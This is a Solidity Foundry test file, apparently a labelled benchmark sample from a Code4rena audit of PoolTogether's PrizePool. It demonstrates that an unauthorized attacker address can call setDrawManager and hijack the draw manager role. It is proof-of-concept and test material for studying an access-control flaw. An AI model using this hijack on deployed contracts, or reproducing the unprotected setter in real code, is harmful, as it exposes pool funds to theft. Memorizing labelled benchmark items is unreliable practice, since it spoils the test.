// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2023-07-pooltogether__M6
// Labeled bug: setDrawManager is callable by the first caller to set a malicious drawManager.
// Test attempts to call setDrawManager as an unauthorized attacker to verify whether it is unprotected.
pragma solidity ^0.8.19;

import "forge-std/Test.sol";
import {
    PrizePool,
    ConstructorParams,
    IERC20,
    TwabController
} from "../../contracts/code4rena/2023-07-pooltogether/M6_PrizePool.sol";

contract MockTwabController {
    function PERIOD_OFFSET() external pure returns (uint48) {
        return 0;
    }

    function PERIOD_LENGTH() external pure returns (uint48) {
        return 1 days;
    }
}

contract PrizePoolPocTest is Test {
    PrizePool public prizePool;
    address public creator = makeAddr("creator");
    address public attacker = makeAddr("attacker");

    function setUp() public {
        MockTwabController twab = new MockTwabController();
        ConstructorParams memory params = ConstructorParams({
            prizeToken: IERC20(makeAddr("prizeToken")),
            twabController: TwabController(address(twab)),
            creator: creator,
            tierLiquidityUtilizationRate: 5e17,
            drawPeriodSeconds: 1 days,
            firstDrawOpensAt: uint48(2 days),
            grandPrizePeriodDraws: 30,
            numberOfTiers: 4,
            tierShares: 100,
            canaryShares: 4,
            reserveShares: 30,
            drawTimeout: 10
        });
        prizePool = new PrizePool(params);
    }

    function test_setDrawManager_hijack() public {
        vm.prank(attacker);
        prizePool.setDrawManager(attacker);
        assertEq(prizePool.drawManager(), attacker);
    }
}
